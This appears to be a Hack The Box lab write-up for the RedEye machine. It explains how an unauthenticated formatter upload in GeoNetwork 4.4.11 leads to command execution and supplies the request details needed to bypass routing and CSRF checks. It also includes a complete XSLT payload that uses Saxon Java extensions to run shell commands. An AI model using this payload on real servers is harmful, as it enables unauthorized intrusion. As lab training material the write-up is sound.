# Hack The Box: RedEye

## Overview

**Target:** `10.129.228.56` (GN01)  
**Domain:** `airways.htb` — DC01 `192.168.100.1`, WKSTN01 `192.168.100.3`, GN01 `192.168.100.2`  
**Starting point:** nothing (unauthenticated)

RedEye is a Debian 13 host that runs GeoNetwork 4.4.11 and Rocket.Chat 8.8 next to a small raster-ingest pipeline. The way in is an unauthenticated upload in GeoNetwork:

1. Unauthenticated formatter upload in GeoNetwork → XSLT with Java extension calls → command execution as `geonetwork`.

## 1. Enumeration

A full TCP scan shows four ports:

```text
22/tcp    ssh
80/tcp    http      nginx
443/tcp   https     nginx
3000/tcp  Rocket.Chat
```

nginx routes by `Host` header. `geo.airways.htb` serves GeoNetwork 4.4.11 under `/geonetwork`, `chat.airways.htb` serves Rocket.Chat 8.8 on port 3000 and `sts.airways.htb` is the AD FS endpoint for the domain (one relying party: Rocket.Chat). GeoNetwork's own Jetty listener only exists on `127.0.0.1:8080`.

Public record IDs come from `/geonetwork/srv/api/sitemap`; `GET /geonetwork/srv/api/info` hands every anonymous client the cookies used below.

A fresh instance takes about four minutes after boot before nginx stops answering with its "Starting up…" placeholder page (HTTP 502) and forwards to GeoNetwork.

## 2. GeoNetwork: unauthenticated formatter upload

GeoNetwork lets an administrator install "formatters", XSLT bundles that render a metadata record. The upload endpoint is `FormatterAdminApi.addFormatter`:

```java
@RequestMapping(
    method = RequestMethod.POST,
    value = "/{portal}/api/formatters",
    produces = {MediaType.APPLICATION_JSON_VALUE})
@ResponseBody
@ResponseStatus(value = HttpStatus.CREATED)
public void addFormatter(@RequestParam("file") MultipartFile[] file) throws Exception {
```

Every other method in that class carries `@PreAuthorize("hasAuthority('UserAdmin')")`. This one does not, so the only gate is Spring Security's CSRF filter, which is satisfied by echoing the anonymous `XSRF-TOKEN` cookie in an `X-XSRF-TOKEN` header.

Two request details are not obvious and cost a lot of time:

- The handler declares `produces = application/json`. Without `Accept: application/json` Spring does not select the mapping, the request falls through to the legacy Jeeves dispatcher and the answer is a misleading `ServiceNotFoundEx: Service not found`.
- The request needs `Host: geo.airways.htb`, otherwise nginx does not route to GeoNetwork.

A formatter is a zip with a `view.xsl` at its root. Rendering it, `GET /geonetwork/srv/api/records/<uuid>/formatters/<name>?…`, compiles that stylesheet with Saxon-B 9.1.0.8 (XSLT 2.0) and passes the request parameters as stylesheet parameters. Saxon-B still allows reflexive Java extension functions, `xsl:result-document` with `file:` URIs and `unparsed-text()`, which is everything needed for command execution as the `geonetwork` user:

```xml
<xsl:stylesheet version="2.0"
  xmlns:xsl="http://www.w3.org/1999/XSL/Transform"
  xmlns:rt="java:java.lang.Runtime"
  xmlns:pr="java:java.lang.Process"
  exclude-result-prefixes="rt pr">
  <xsl:output method="text"/>
  <!-- c = shell script body, f = unique id used for the temp file names -->
  <xsl:param name="c"/>
  <xsl:param name="f">0</xsl:param>
  <xsl:template match="/">
    <xsl:result-document href="file:///tmp/{concat('run-', $f, '.sh')}" method="text">
      <xsl:value-of select="concat('exec &gt; /var/lib/geonetwork/data/resources/htmlcache/', $f, '.txt 2&gt;&amp;1')"/>
      <xsl:text>&#10;</xsl:text>
      <xsl:value-of select="$c"/>
    </xsl:result-document>
    <xsl:variable name="p" select="rt:exec(rt:getRuntime(), concat('/bin/sh /tmp/run-', $f, '.sh'))"/>
    <xsl:value-of select="pr:waitFor($p)"/>
    <xsl:value-of select="unparsed-text(concat('file:///var/lib/geonetwork/data/resources/htmlcache/', $f, '.txt'))"/>
  </xsl:template>
</xsl:stylesheet>
```

The script is written to a file first because `Runtime.exec` takes a single string; `pr:waitFor` blocks until it finishes and returns its exit code, and `unparsed-text` returns the captured output. The response is therefore `<exit code><output>` in a single request.

```bash
$ python3 gn.py 'id; hostname'
uid=999(geonetwork) gid=989(geonetwork) groups=989(geonetwork)
GN01
```

GN01 listens on more services than it exposes: PostgreSQL and MongoDB on loopback, GeoNetwork on `127.0.0.1:8080`, Rocket.Chat on `:3000` and, on all interfaces, `*:41785` (section 6).

